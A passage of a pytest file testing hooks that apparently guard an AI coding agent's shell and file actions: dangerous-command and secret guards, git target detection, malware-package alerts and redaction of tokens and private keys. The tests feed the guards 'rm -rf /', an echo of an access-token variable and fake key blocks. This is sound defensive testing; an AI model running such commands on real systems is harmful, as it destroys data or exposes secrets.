        for g in hooks["PreToolUse"]
        for h in g["hooks"]
        if "dangerous-command-guard" in h["command"]
        or "private-email-guard" in h["command"]
        or "secret-upload-guard" in h["command"]
    ]
    assert len(guard) == 3 and all(h.get("onFailure") == "block" for h in guard)
    others = [
        h for ev, gs in hooks.items() for g in gs for h in g["hooks"] if h not in guard
    ]
    assert not [h for h in others if h.get("onFailure")]


def test_rearm_baseline_is_per_repo(tmp_path):
    # An empty worktree must not reset main's baseline in the same session
    main, wt = tmp_path / "main", tmp_path / "wt"
    for repo in (main, wt):
        repo.mkdir()
        init_git_repo(repo)
    _comment_heavy_file(main / "new.py")
    payload = _stop_payload(tmp_path)
    env = base_env(TMPDIR=str(tmp_path))
    run = lambda cwd: run_hook(
        "compress-comments-reminder.sh", cwd=cwd, stdin=payload, env=env
    )
    assert stop_blocked(run(main))
    assert stop_allowed(run(wt))
    assert stop_allowed(run(main))


def test_review_reminder_counts_a_dispatched_review_agent(tmp_path):
    # Subagent reviews use general-purpose agents, not the code-review skill
    init_git_repo(tmp_path)
    (tmp_path / "changed.py").write_text(_code_lines(30))
    dispatch = json.dumps(
        {
            "message": {
                "content": [
                    {
                        "type": "tool_use",
                        "name": "Agent",
                        "input": {
                            "description": "Review Task 8 implementation",
                            "subagent_type": "general-purpose",
                            "prompt": "Review the diff for task 8.",
                        },
                    }
                ]
            }
        }
    )
    r = _run_review(tmp_path, _review_payload(tmp_path, extra_lines=[dispatch]))
    assert stop_allowed(r)


@pytest.mark.parametrize(
    "description,reviewed",
    [
        ("Re-review task 5 fixes", True),
        ("Final whole-branch review phase 0a", True),
        ("Adversarial review of item 1", True),
        ("Add product review form", False),
        ("Fix final review blockers", False),
        ("Final review fix wave", False),
    ],
)
def test_review_reminder_agent_description_names_the_job(
    tmp_path, description, reviewed
):
    init_git_repo(tmp_path)
    (tmp_path / "changed.py").write_text(_code_lines(30))
    dispatch = json.dumps(
        {
            "message": {
                "content": [
                    {
                        "type": "tool_use",
                        "name": "Agent",
                        "input": {"description": description, "prompt": "…"},
                    }
                ]
            }
        }
    )
    r = _run_review(tmp_path, _review_payload(tmp_path, extra_lines=[dispatch]))
    assert stop_blocked(r) is not reviewed
    assert r.returncode == 0


def test_review_reminder_ignores_non_review_agent(tmp_path):
    init_git_repo(tmp_path)
    (tmp_path / "changed.py").write_text(_code_lines(30))
    dispatch = json.dumps(
        {
            "message": {
                "content": [
                    {
                        "type": "tool_use",
                        "name": "Agent",
                        "input": {
                            "description": "Implement Task 9",
                            "subagent_type": "general-purpose",
                            "prompt": "Implement task 9; a reviewer will check it later.",
                        },
                    }
                ]
            }
        }
    )
    r = _run_review(tmp_path, _review_payload(tmp_path, extra_lines=[dispatch]))
    assert stop_blocked(r)


# ── Session growth is a net diff, not a sum of commits ──────────────────────────────
def _long_comment_file(path):
    path.write_text(
        "".join(
            f"# this comment explains step {i} at some length\nx{i} = {i}\n"
            for i in range(30)
        )
    )


def test_compress_comments_rewriting_comments_is_not_growth(tmp_path):
    run = init_git_repo(tmp_path)
    (tmp_path / "base.txt").write_text("base\n")
    _commit_dated(tmp_path, run, "1999-01-01T00:00:00", "before the session")
    f = tmp_path / "mod.py"
    _long_comment_file(f)
    _commit_dated(tmp_path, run, "2025-06-01T00:00:00", "add commented code")
    payload = _stop_payload(tmp_path)
    assert stop_blocked(_run_cc(tmp_path, payload))
    # Compress every comment and commit: fewer comment lines than before, not more
    f.write_text("".join(f"# step {i}\nx{i} = {i}\n" for i in range(30)))
    _commit_dated(tmp_path, run, "2025-06-02T00:00:00", "compress comments")
    skill_run = _stop_payload(tmp_path, extra_lines=[_skill_line()])
    assert stop_allowed(_run_cc(tmp_path, skill_run))


def test_review_reminder_rewrite_after_review_is_not_growth(tmp_path):
    run = init_git_repo(tmp_path)
    (tmp_path / "base.txt").write_text("base\n")
    _commit_dated(tmp_path, run, "1999-01-01T00:00:00", "before the session")
    f = tmp_path / "mod.py"
    _long_comment_file(f)
    _commit_dated(tmp_path, run, "2025-06-01T00:00:00", "add code")
    payload = _review_payload(tmp_path, extra_lines=[REVIEW_LINE])
    assert stop_allowed(_run_review(tmp_path, payload))  # review ran: baseline seeded
    f.write_text("".join(f"# step {i}\nx{i} = {i}\n" for i in range(30)))
    _commit_dated(tmp_path, run, "2025-06-02T00:00:00", "comment-only rewrite")
    assert stop_allowed(_run_review(tmp_path, payload))


def test_session_growth_excludes_lines_committed_before_the_session(tmp_path):
    # Lines that predate the session never count, even if the file changes later
    run = init_git_repo(tmp_path)
    _long_comment_file(tmp_path / "old.py")
    _commit_dated(tmp_path, run, "1999-01-01T00:00:00", "before the session")
    (tmp_path / "old.py").write_text((tmp_path / "old.py").read_text() + "y = 1\n")
    _commit_dated(tmp_path, run, "2025-06-01T00:00:00", "one code line")
    assert stop_allowed(_run_cc(tmp_path, _stop_payload(tmp_path)))


def test_session_growth_shallow_clone_does_not_count_the_whole_repo(tmp_path):
    # A shallow clone can hide every pre-session commit; that must not make the whole
    # tree count as added
    src = tmp_path / "src"
    src.mkdir()
    run = init_git_repo(src)
    _long_comment_file(src / "old.py")
    _commit_dated(src, run, "1999-01-01T00:00:00", "old")
    (src / "other.py").write_text("z = 1\n")
    _commit_dated(src, run, "2025-06-01T00:00:00", "in session")
    clone = tmp_path / "clone"
    subprocess.run(
        ["git", "clone", "-q", "--depth", "1", f"file://{src}", str(clone)], check=True
    )
    assert stop_allowed(_run_cc(clone, _stop_payload(clone)))


# The dev-hooks mod recognises the guard's questions by this prefix and puts them to the
# person in a dialog (register.tsx GUARD_PREFIX); an ask without it would fall through to
# the normal permission flow, which auto mode answers.
GUARD_PREFIX = "dev-hooks guard — "


def _guard_reason(r):
    return json.loads(r.stdout)["hookSpecificOutput"]["permissionDecisionReason"]


def test_every_guard_ask_carries_the_mod_prefix(tmp_path, secret_tree):
    init_git_repo(tmp_path)
    asks = [
        _guard("rm -rf /", DEV_HOOKS_GUARD_DENY="ask"),
        _guard("git commit -m wip", cwd=tmp_path, DEV_HOOKS_GUARD_MAIN="1"),
        # Claude's per-command dialog wait (read by the mod) must not hide the commit.
        _guard(
            "DEV_HOOKS_GUARD_DIALOG_TIMEOUT=600 git commit -m wip",
            cwd=tmp_path,
            DEV_HOOKS_GUARD_MAIN="1",
        ),
        _guard_in(
            secret_tree,
            'echo "${BWS_ACCESS_TOKEN:-UNSET}"',
            DEV_HOOKS_GUARD_SECRETS="ask",
        ),
    ]
    for r in asks:
        assert _decision(r) == "ask"
        assert _guard_reason(r).startswith(GUARD_PREFIX), _guard_reason(r)


def test_guard_prefix_matches_the_mod():
    source = (DEV_HOOKS / "hooks" / "register.tsx").read_text()
    assert f"export const GUARD_PREFIX = '{GUARD_PREFIX}'" in source


# The email guard lists its addresses after this marker; the mod reads them from there to
# offer "Allow for this session" (register.tsx EMAIL_ASK_MARK).
EMAIL_ASK_MARK = "Not on your allowed list (DEV_HOOKS_ALLOWED_EMAILS): "
EMAIL_DEST_MARK = "Destination: "


def test_email_ask_marker_matches_the_mod():
    source = (DEV_HOOKS / "hooks" / "register.tsx").read_text()
    assert f"export const EMAIL_ASK_MARK = '{EMAIL_ASK_MARK}'" in source
    assert f"export const DEST_MARK = '{EMAIL_DEST_MARK}'" in source


# ── The directory a git command actually runs in ─────────────────────────────────────
# Three hooks used to judge the session's cwd instead of the repo the command targets
# (`cd other-repo && git commit`, `git -C other-repo push`).
@pytest.mark.parametrize(
    "command, words, expected",
    [
        ("git commit -m x", ("commit",), "/s"),
        ("cd /r && git commit -m x", ("commit",), "/r"),
        ("cd sub && git -c user.name=t commit -m x", ("commit",), "/s/sub"),
        ("git -C /r push", ("push",), "/r"),
        ("cd /a; git -C ../b push origin main", ("push",), "/b"),
        ("FOO=1 sudo git -C /r commit -m 'cd /x && git commit'", ("commit",), "/r"),
        (
            "cd /r && git status && git worktree add ../wt -b x",
            ("worktree", "add"),
            "/r",
        ),
        ("echo git commit", ("commit",), "/s"),
        ("cd '/r w' && git commit", ("commit",), "/r w"),
        ("cd /r && git commit 'unbalanced", ("commit",), "/s"),
    ],
)
def test_git_target_dir(command, words, expected):
    sys.path.insert(0, str(HOOKS / "lib"))
    from hook_helpers import git_target_dir

    assert git_target_dir(command, "/s", words) == expected


def _branch_repo(path, branch):
    path.mkdir(parents=True)
    run = init_git_repo(path)
    run("commit", "-q", "--allow-empty", "-m", "init")
    if branch != "main":
        run("checkout", "-q", "-b", branch)
    return path


def test_guard_main_check_follows_cd_into_a_repo_on_main(tmp_path):
    main_repo = _branch_repo(tmp_path / "on-main", "main")
    feature = _branch_repo(tmp_path / "on-feature", "feature")
    r = _guard(
        f"cd {main_repo} && git commit -m wip", cwd=feature, DEV_HOOKS_GUARD_MAIN="1"
    )
    assert _decision(r) == "ask"
    r = _guard(f"git -C {main_repo} push", cwd=feature, DEV_HOOKS_GUARD_MAIN="1")
    assert _decision(r) == "ask"


def test_guard_main_check_ignores_the_session_repo_when_cd_leaves_it(tmp_path):
    main_repo = _branch_repo(tmp_path / "on-main", "main")
    feature = _branch_repo(tmp_path / "on-feature", "feature")
    r = _guard(
        f"cd {feature} && git commit -m wip", cwd=main_repo, DEV_HOOKS_GUARD_MAIN="1"
    )
    assert r.stdout.strip() == ""


def test_ci_watch_follows_cd_into_the_pushed_repo(tmp_path):
    (tmp_path / "pushed").mkdir()
    (tmp_path / "session").mkdir()
    pushed = _ci_repo(tmp_path / "pushed")
    session = _ci_repo(tmp_path / "session", workflows=False)
    r = _ci_watch(f"cd {pushed} && git push", cwd=session)
    assert_json_with(r.stdout, "You just pushed")
    r = _ci_watch(f"cd {session} && git push", cwd=pushed)
    assert r.stdout.strip() == ""


def _provisioned_main(tmp_path):
    """A main checkout with one gitignored file, and a worktree of it at tmp_path/wt."""
    main_repo = tmp_path / "main"
    main_repo.mkdir()
    run = init_git_repo(main_repo)
    (main_repo / ".gitignore").write_text("local.env\n")
    (main_repo / "local.env").write_text("X=1\n")
    run("add", ".gitignore")
    run("commit", "-q", "-m", "init")
    run("worktree", "add", "-q", str(tmp_path / "wt"), "-b", "wt")
    return main_repo


def test_worktree_provision_follows_cd_into_the_main_checkout(tmp_path):
    main_repo = _provisioned_main(tmp_path)
    elsewhere = tmp_path / "elsewhere"
    elsewhere.mkdir()
    payload = {
        "tool_input": {"command": f"cd {main_repo} && git worktree add ../wt -b wt"},
        "cwd": str(elsewhere),
        "session_id": "w1",
    }
    r = run_hook(
        "worktree-provision-reminder.sh",
        stdin=json.dumps(payload),
        env=base_env(DEV_HOOKS_WORKTREE_PROVISION=None, TMPDIR=str(tmp_path)),
    )
    assert "local.env" in r.stdout


@pytest.mark.parametrize("with_env", [True, False])
def test_worktree_provision_lists_only_the_state_the_app_reads(tmp_path, with_env):
    # Reported on this repo as ", plans, plugins/ (2 missing), .ruby-lsp/ (5 missing), tests":
    # an empty entry, caches nested below a tracked dir, and a dir named for one ignored child.
    main_repo = tmp_path / "main"
    main_repo.mkdir()
    run = init_git_repo(main_repo)
    (main_repo / ".gitignore").write_text(
        "__pycache__/\nplans/automation-reviews/\n.ruby-lsp/\n.env\n.env.prod\n*.bak*\n"
    )
    for rel in ["tests/test_a.py", "plans/notes.md", "plugins/x/lib/a.py"]:
        (main_repo / rel).parent.mkdir(parents=True, exist_ok=True)
        (main_repo / rel).write_text("x\n")
    run("add", "-A")
    run("commit", "-q", "-m", "init")
    for rel in [
        "tests/__pycache__/a.pyc",
        "plugins/x/lib/__pycache__/a.pyc",
        "plans/automation-reviews/r.md",
        ".ruby-lsp/cache",
        # setup-worktree.sh skips these on purpose, so they are never "missing".
        ".env.prod",
        "plans/notes.md.bak",
        *([".env"] if with_env else []),
    ]:
        (main_repo / rel).parent.mkdir(parents=True, exist_ok=True)
        (main_repo / rel).write_text("x\n")
    run("worktree", "add", "-q", str(tmp_path / "wt"), "-b", "wt")
    payload = {
        "tool_input": {"command": f"git worktree add {tmp_path / 'wt'} -b wt"},
        "cwd": str(main_repo),
        "session_id": "w3",
    }
    r = run_hook(
        "worktree-provision-reminder.sh",
        stdin=json.dumps(payload),
        env=base_env(DEV_HOOKS_WORKTREE_PROVISION=None),
    )
    text = json.loads(r.stdout)["hookSpecificOutput"]["additionalContext"]
    listed = text.split("main checkout has: ", 1)[1].split(". A fresh worktree", 1)[0]
    expected = [".env"] * with_env + ["plans/automation-reviews"]
    assert listed.split(", ") == expected, listed


@pytest.mark.parametrize(
    "command",
    [
        "echo 'git worktree add ../wt -b wt'",
        "git commit -m 'before git worktree add'",
        "git worktree list",
    ],
)
def test_worktree_provision_silent_on_a_command_that_only_mentions_it(
    command, tmp_path
):
    main_repo = _provisioned_main(tmp_path)
    payload = {
        "tool_input": {"command": command},
        "cwd": str(main_repo),
        "session_id": "w2",
    }
    r = run_hook(
        "worktree-provision-reminder.sh",
        stdin=json.dumps(payload),
        env=base_env(DEV_HOOKS_WORKTREE_PROVISION=None, TMPDIR=str(tmp_path)),
    )
    assert r.stdout.strip() == ""


# ── sfw-alert-reminder.sh (PostToolUse / PostToolUseFailure Bash) ────────────────────
# sfw-free 1.15.6's own report text: the block is a real `sfw npm pack lodahs` run
# (2026-11-08); the warning layout is its free report's (`packageWarnMessage` + ` - id - url`).
SFW_BLOCK = """npm error code E403
npm error 403 403 Forbidden - GET https://registry.npmjs.org/lodahs/-/lodahs-0.0.1-security.tgz

=== Socket Firewall ===

 - blocked npm package: name: lodahs; version: 0.0.1-security; reason: malware (critical) - https://socket.dev/npm/package/lodahs/alerts/0.0.1-security

For more information, check https://socket.dev.
"""
SFW_WARN = """added 3 packages in 2s

=== Socket Firewall ===
 - 3 packages fetched successfully
Potential malware detected with AI scan. Not blocked by sfw-free:
 - left-padd@1.0.2 - https://socket.dev/npm/package/left-padd/alerts/1.0.2
"""
SFW_ENTERPRISE_BLOCK = """
=== Socket Firewall ===

  Blocked Packages:

  BLOCKED: lodahs@0.0.1-security
    Registry: npm
"""


def _sfw(event="PostToolUse", *, stdout="", stderr="", error=None, **env_overrides):
    env_overrides.setdefault("DEV_HOOKS_SFW_ALERT", None)
    payload = {
        "hook_event_name": event,
        "tool_name": "Bash",
        "tool_input": {"command": "npm install left-padd"},
        "cwd": "/tmp",
        "session_id": "s1",
    }
    if event == "PostToolUseFailure":
        payload["error"] = error if error is not None else "Exit code 1\n" + stderr
    else:
        payload["tool_response"] = {
            "stdout": stdout, "stderr": stderr, "interrupted": False, "isImage": False,
        }  # fmt: skip
    return run_hook(
        "sfw-alert-reminder.sh",
        stdin=json.dumps(payload),
        env=base_env(**env_overrides),
    )


def _sfw_context(r, event):
    assert r.returncode == 0
    out = json.loads(r.stdout)["hookSpecificOutput"]
    assert out["hookEventName"] == event
    return out["additionalContext"]


def test_sfw_block_in_a_failed_command_says_stop():
    # A block makes sfw exit 1, so the call arrives as PostToolUseFailure with the text in `error`.
    msg = _sfw_context(
        _sfw("PostToolUseFailure", stderr=SFW_BLOCK), "PostToolUseFailure"
    )
    assert "lodahs" in msg and "0.0.1-security" in msg and "malware (critical)" in msg
    assert "Stop" in msg and "command npm" in msg and "Mick" in msg


def test_sfw_block_seen_through_a_pipe_on_stdout():
    # `… 2>&1 | tail` exits 0 and moves sfw's stderr into stdout.
    msg = _sfw_context(_sfw(stdout=SFW_BLOCK), "PostToolUse")
    assert "blocked a package" in msg and "lodahs" in msg


def test_sfw_ai_warning_says_stop_and_names_the_package():
    msg = _sfw_context(_sfw(stderr=SFW_WARN), "PostToolUse")
    assert "left-padd@1.0.2" in msg and "AI scan" in msg
    assert "may already be installed" in msg and "Stop" in msg
    assert "blocked a package" not in msg


def test_sfw_enterprise_block_wording_also_counts():
    msg = _sfw_context(_sfw(stderr=SFW_ENTERPRISE_BLOCK), "PostToolUse")
    assert "BLOCKED: lodahs@0.0.1-security" in msg


def test_sfw_report_with_colour_codes_still_matches():
    coloured = SFW_BLOCK.replace(
        "=== Socket Firewall ===",
        "\x1b[1m\x1b[32m=== Socket Firewall ===\x1b[39m\x1b[22m",
    ).replace(" - blocked npm package:", " - \x1b[31mblocked npm package:\x1b[39m")
    assert "lodahs" in _sfw_context(_sfw(stderr=coloured), "PostToolUse")


SFW_QUIET = [
    "added 12 packages in 1s\n",
    # the verbose banner on a clean, routed run
    "Protected by Socket Firewall\nadded 1 package in 1s\n",
    # docs and searches that quote sfw's wording, without its report header on a line of its own
    'must exit 1 with "blocked npm\n  package … malware" (it fetches the tarball)\n',
    "SKILL.md:512:=== Socket Firewall ===\nSKILL.md:513: - blocked npm package: name: x\n",
    # the report header with nothing blocked or flagged (a clean run with a summary line)
    "\n=== Socket Firewall ===\n - 3 packages fetched successfully\n",
]


@pytest.mark.parametrize("stderr", SFW_QUIET)
def test_sfw_silent_without_a_block_or_warning(stderr):
    r = _sfw(stderr=stderr)
    assert r.returncode == 0
    assert r.stdout.strip() == ""


def test_sfw_silent_when_opted_out():
    r = _sfw(stderr=SFW_BLOCK, DEV_HOOKS_SFW_ALERT="false")
    assert r.returncode == 0
    assert r.stdout.strip() == ""


def test_sfw_alert_registered_on_both_bash_result_events():
    hooks = json.loads((DEV_HOOKS / "hooks" / "hooks.json").read_text())["hooks"]
    for event in ("PostToolUse", "PostToolUseFailure"):
        commands = [
            h["command"]
            for group in hooks.get(event, [])
            if group.get("matcher") == "Bash"
            for h in group["hooks"]
        ]
        assert any("sfw-alert-reminder.sh" in c for c in commands), event


# ── redact-tool-output.sh (PostToolUse, every tool) ──────────────────────────────────
# Built at run time, so no literal token sits in this file for gitleaks to flag.
GH_TOKEN_SHAPE = "ghp_" + "A1b2C3d4E5" * 4
KEY_VALUE = "Zx9" + "q8W7e6R5t4Y3u2I1o0P" * 2


def _redact(tool, response, **env):
    payload = {
        "tool_name": tool,
        "tool_input": {},
        "tool_response": response,
        "session_id": "r1",
    }
    r = run_hook(
        "redact-tool-output.sh", stdin=json.dumps(payload), env=base_env(**env)
    )
    assert r.returncode == 0, r.stderr
    if not r.stdout.strip():
        return None
    return json.loads(r.stdout)["hookSpecificOutput"]


def test_redact_masks_a_token_in_bash_output_and_keeps_the_shape():
    out = _redact(
        "Bash",
        {"stdout": f"token: {GH_TOKEN_SHAPE}\nok", "stderr": "", "interrupted": False},
    )
    assert out["hookEventName"] == "PostToolUse"
    masked = out["updatedToolOutput"]
    assert GH_TOKEN_SHAPE not in json.dumps(masked)
    assert masked["stdout"] == "token: ghp_[REDACTED]\nok"
    assert masked["interrupted"] is False and masked["stderr"] == ""


def test_redact_masks_an_assignment_in_a_read_file():
    content = f'API_KEY="{KEY_VALUE}"\nNAME=web\n'
    out = _redact(
        "Read", {"type": "text", "file": {"filePath": "/x/.env", "content": content}}
    )
    file = out["updatedToolOutput"]["file"]
    assert KEY_VALUE not in file["content"] and file["content"].endswith("NAME=web\n")
    assert file["filePath"] == "/x/.env"


def test_redact_masks_a_private_key_block_only():
    key = "-----BEGIN OPENSSH PRIVATE KEY-----\nb3BlbnNzaA\n-----END OPENSSH PRIVATE KEY-----"
    out = _redact("Bash", {"stdout": f"before\n{key}\nafter", "stderr": "warn"})
    masked = out["updatedToolOutput"]
    assert masked["stdout"] == "before\n[REDACTED PRIVATE KEY]\nafter"
    assert masked["stderr"] == "warn"
    # a key that ends one string leaves the next one alone
    out = _redact("Bash", {"stdout": key, "stderr": "warn"})
    assert out["updatedToolOutput"] == {
        "stdout": "[REDACTED PRIVATE KEY]",
        "stderr": "warn",
    }


def test_redact_answers_mcp_tools_with_the_mcp_field():
    out = _redact("mcp__x__get", [{"type": "text", "text": f"key {GH_TOKEN_SHAPE}"}])
    assert "updatedToolOutput" not in out
    assert out["updatedMCPToolOutput"] == [
        {"type": "text", "text": "key ghp_[REDACTED]"}
    ]


@pytest.mark.parametrize(
    "response",
    [
        {"stdout": "all tests passed", "stderr": ""},
        # names only: a TOKEN mention without a value
        {"stdout": "set GITHUB_TOKEN in settings", "stderr": ""},
        # an image's base64 is data, not text to mask
        [
            {
                "type": "image",
                "source": {"type": "base64", "data": "AKIA" + "ABCDEFGHIJKLMNOP" + "x"},
            }
        ],
    ],
)
def test_redact_is_silent_on_clean_output(response):
    assert _redact("Bash", response) is None


def test_redact_withholds_everything_when_it_cannot_mask(tmp_path):
    out = _redact(
        "Bash",
        {"stdout": f"token: {GH_TOKEN_SHAPE}", "stderr": "", "interrupted": False},
        PATH=_broken_tool(tmp_path, "sed"),
    )
    masked = out["updatedToolOutput"]
    assert GH_TOKEN_SHAPE not in json.dumps(masked)
    assert masked["stdout"].startswith("[output withheld")
    assert masked["interrupted"] is False


def test_redact_respects_its_opt_out():
    response = {"stdout": f"token: {GH_TOKEN_SHAPE}", "stderr": ""}
    assert _redact("Bash", response, DEV_HOOKS_REDACT_OUTPUT="false") is None


@pytest.mark.parametrize(
    "text",
    [
        # JSON and repr quoting, lowercase names, a URL password
        '{"API_TOKEN": "' + KEY_VALUE + '"}',
        "{'API_TOKEN': '" + KEY_VALUE + "'}",
        "password: " + KEY_VALUE,
        "secret_key=" + KEY_VALUE,
        "DATABASE_URL=postgres://app:" + KEY_VALUE + "@db.internal/app",
    ],
)
def test_redact_masks_other_value_shapes(text):
    out = _redact("Bash", {"stdout": text, "stderr": ""})
    assert KEY_VALUE not in json.dumps(out["updatedToolOutput"])


def test_redact_leaves_code_that_only_names_a_secret_alone():
    code = (
        "secret_key: Rails.application.credentials.secret_key_base\npassword: hunter2\n"
    )
    assert _redact("Read", {"type": "text", "file": {"content": code}}) is None


def test_redact_masks_a_pgp_key_and_a_bare_string_result():
    key = "-----BEGIN PGP PRIVATE KEY BLOCK-----\nlQOYBF\n-----END PGP PRIVATE KEY BLOCK-----"
    assert _redact("Bash", {"stdout": key})["updatedToolOutput"] == {
        "stdout": "[REDACTED PRIVATE KEY]"
    }
    assert _redact("mcp__x__y", f"key {GH_TOKEN_SHAPE}")["updatedMCPToolOutput"] == (
        "key ghp_[REDACTED]"
    )


def test_redact_masks_a_large_result():
    # MAX_ARG_STRLEN: one argv string over 128 KB is refused
    big = "x" * 200_000 + f"\nTOKEN={KEY_VALUE}\n"
    out = _redact("Bash", {"stdout": big, "stderr": ""})["updatedToolOutput"]
    assert KEY_VALUE not in out["stdout"] and out["stdout"].startswith("xxx")


def test_redact_withholds_rather_than_misplace_a_string_holding_the_separator():
    out = _redact("Bash", {"a": "p\n\x1e\nq", "stdout": f"TOKEN={KEY_VALUE}"})
    masked = out["updatedToolOutput"]
    assert KEY_VALUE not in json.dumps(masked)
    assert masked["stdout"].startswith("[output withheld")


def _writeback(tool, tool_input, tmp_path=None):
    payload = {"tool_name": tool, "tool_input": tool_input, "session_id": "w1"}
    r = run_hook(
        "redacted-writeback-guard.sh", stdin=json.dumps(payload), env=base_env()
    )
    assert r.returncode == 0, r.stderr
    return json.loads(r.stdout)["hookSpecificOutput"] if r.stdout.strip() else None


def test_writeback_asks_before_the_marker_enters_a_file(tmp_path):
    f = tmp_path / "config.rb"
    f.write_text("TOKEN = ENV.fetch('X')\n")
    out = _writeback(
        "Write", {"file_path": str(f), "content": "API_KEY = [REDACTED]\n"}
    )
    assert out["permissionDecision"] == "ask"
    assert out["permissionDecisionReason"].startswith(GUARD_PREFIX)
    edit = {"file_path": str(f), "old_string": "a", "new_string": "k: [REDACTED JWT]"}
    assert _writeback("Edit", edit)["permissionDecision"] == "ask"


def test_writeback_is_silent_without_the_marker_or_where_it_already_is(tmp_path):
    f = tmp_path / "test_redact.py"
    f.write_text('assert out == "ghp_[REDACTED]"\n')
    assert _writeback("Write", {"file_path": str(f), "content": "x = 1\n"}) is None
    edit = {"file_path": str(f), "old_string": "x", "new_string": "y = '[REDACTED]'"}
    assert _writeback("Edit", edit) is None
